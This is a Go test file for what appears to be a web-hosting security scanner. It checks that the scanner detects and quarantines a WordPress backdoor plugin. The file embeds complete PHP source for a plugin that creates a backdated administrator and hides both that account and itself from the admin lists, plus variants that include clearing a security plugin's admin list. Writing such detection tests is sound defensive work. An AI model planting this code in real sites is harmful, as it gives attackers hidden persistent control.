package checks

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

// hiddenAdminPluginSource creates an administrator, backdates it and hides
// both the account and itself. It is plain text, so entropy says nothing.
const hiddenAdminPluginSource = `<?php
/* Plugin Name: Example Tools */
define('EXAMPLE_SLUG', plugin_basename(__FILE__));
class Example_Tools {
    public static function create() {
        global $wpdb;
        $uid = wp_insert_user([
            'user_login' => self::login(),
            'user_pass'  => self::pass(),
            'role'       => 'administrator',
        ]);
        $wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', 1)], ['ID' => $uid]);
    }
    public static function users($q) {
        global $wpdb;
        $q->query_where .= $wpdb->prepare(" AND {$wpdb->users}.user_login != %s", self::login());
    }
    public static function plugins($plugins) {
        unset($plugins[EXAMPLE_SLUG]);
        return $plugins;
    }
}
register_activation_hook(__FILE__, ['Example_Tools', 'create']);
add_filter('pre_user_query', ['Example_Tools', 'users'], 1);
add_filter('all_plugins', ['Example_Tools', 'plugins'], 1);
function example_page() { ?>
<div class="wrap"><h1>Example Tools</h1></div>
<?php }
`

// hiddenAdminNearMisses each lack one fact, or hold it only as text.
var hiddenAdminNearMisses = map[string]string{
	"no account created":     strings.Replace(hiddenAdminPluginSource, "wp_insert_user(", "example_lookup(", 1),
	"method of that name":    strings.Replace(hiddenAdminPluginSource, "= wp_insert_user(", "= $this->wp_insert_user(", 1),
	"ordinary role":          strings.Replace(hiddenAdminPluginSource, "'administrator'", "'subscriber'", 1),
	"date left alone":        strings.Replace(hiddenAdminPluginSource, "'user_registered' =>", "'display_name' =>", 1),
	"accounts stay listed":   strings.Replace(hiddenAdminPluginSource, "add_filter('pre_user_query'", "add_filter('example_query'", 1),
	"query left alone":       strings.Replace(hiddenAdminPluginSource, "$q->query_where .=", "$q->example_note .=", 1),
	"plugin stays listed":    strings.Replace(hiddenAdminPluginSource, "add_filter('all_plugins'", "add_filter('example_plugins'", 1),
	"does not name itself":   strings.Replace(hiddenAdminPluginSource, "plugin_basename(__FILE__)", "'example/example.php'", 1),
	"signature list, nowdoc": "<?php\n$samples = <<<'EOT'\n" + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n") + "\nEOT;\n",
	"block comment":          "<?php\n/*\n" + strings.NewReplacer("<?php\n", "", "/* Plugin Name: Example Tools */\n", "").Replace(hiddenAdminPluginSource) + "\n*/\necho 'ok';\n",
	"after halt compiler":    "<?php\n__halt_compiler();\n" + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n"),
}

func TestHidesCreatedAdmin(t *testing.T) {
	if !hidesCreatedAdmin(hiddenAdminPluginSource) {
		t.Fatal("the backdoor plugin was not recognized")
	}
	variants := map[string]string{
		"wp_create_user and set_role": strings.NewReplacer("wp_insert_user([", "wp_create_user([", "'role'       => 'administrator',", "",
			"$wpdb->update(", "(new WP_User($uid))->set_role('administrator');\n        $wpdb->update(").Replace(hiddenAdminPluginSource),
		"actions and double quotes": strings.NewReplacer("add_filter('pre_user_query'", `add_action( "pre_user_query"`, "add_filter('all_plugins'", `add_action( "all_plugins"`).Replace(hiddenAdminPluginSource),
		"scanner list instead of date": strings.Replace(hiddenAdminPluginSource, "$wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', 1)], ['ID' => $uid]);",
			"wfConfig::set('adminUserList', '');", 1),
	}
	for name, source := range variants {
		if source == hiddenAdminPluginSource || !hidesCreatedAdmin(source) {
			t.Errorf("%s: not recognized", name)
		}
	}
	for name, source := range hiddenAdminNearMisses {
		if source == hiddenAdminPluginSource {
			t.Errorf("%s: the case changes nothing", name)
		}
		if hidesCreatedAdmin(source) {
			t.Errorf("%s: recognized as a backdoor", name)
		}
	}
}

func TestHiddenAdminPluginIsQuarantinedWhole(t *testing.T) {
	const plugin = "wp-content/plugins/example/example.php"
	infected := wholeFileShell + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n")
	for _, tc := range []struct {
		name, rel, source string
		listed, known     bool
		quarantined       bool
	}{
		{name: "unknown plugin", rel: plugin, source: hiddenAdminPluginSource, quarantined: true},
		{name: "with a removable injection", rel: plugin, source: infected, quarantined: true},
		{name: "not in the release", rel: plugin, source: hiddenAdminPluginSource, known: true, quarantined: true},
		{name: "unpacked upload", rel: "wp-content/upgrade/example/example.php", source: hiddenAdminPluginSource, quarantined: true},
		// Moving these takes a page or the site down, so they stay for review.
		{name: "shipped by the release", rel: plugin, source: hiddenAdminPluginSource, listed: true, known: true},
		{name: "theme file", rel: "wp-content/themes/example/functions.php", source: hiddenAdminPluginSource},
		{name: "near miss", rel: plugin, source: hiddenAdminNearMisses["date left alone"]},
	} {
		for _, path := range []string{"batch", "full scan"} {
			t.Run(tc.name+" "+path, func(t *testing.T) {
				root, _ := redirectQuarantineForFullScan(t)
				stubPackageListing(t, func(string) (bool, bool) { return tc.listed, tc.known })
				content := []byte(tc.source)
				file := filepath.Join(root, "public_html", filepath.FromSlash(tc.rel))
				writeYARATarget(t, file, content)
				f := testYARAFinding(t, acceptedYARAMatch(), file, content, hashBytes(content))
				if path == "batch" {
					AutoQuarantineFiles(yaraResponseConfig(t), []alert.Finding{f})
				} else {
					(SiteTarget{}).QuarantineFindingFile(f)
				}
				if exists(file) == tc.quarantined {
					t.Fatalf("file still there = %v, want %v", exists(file), !tc.quarantined)
				}
				if !tc.quarantined {
					if after, err := os.ReadFile(file); err != nil || string(after) != tc.source {
						t.Fatalf("the file kept for review changed: %v", err)
					}
				}
			})
		}
	}
}

// The structural proof belongs to YARA matches. A finding of another check
// still needs the entropy or hex density bar.
func TestHiddenAdminProofNeedsAYARAMatch(t *testing.T) {
	f := alert.Finding{Check: "signature_match_realtime", Details: "Category: webshell"}
	if realtimeMatchAt(f, "/home/alice/example.php", []byte(hiddenAdminPluginSource), nil) {
		t.Fatal("a signature finding used the YARA proof")
	}
}
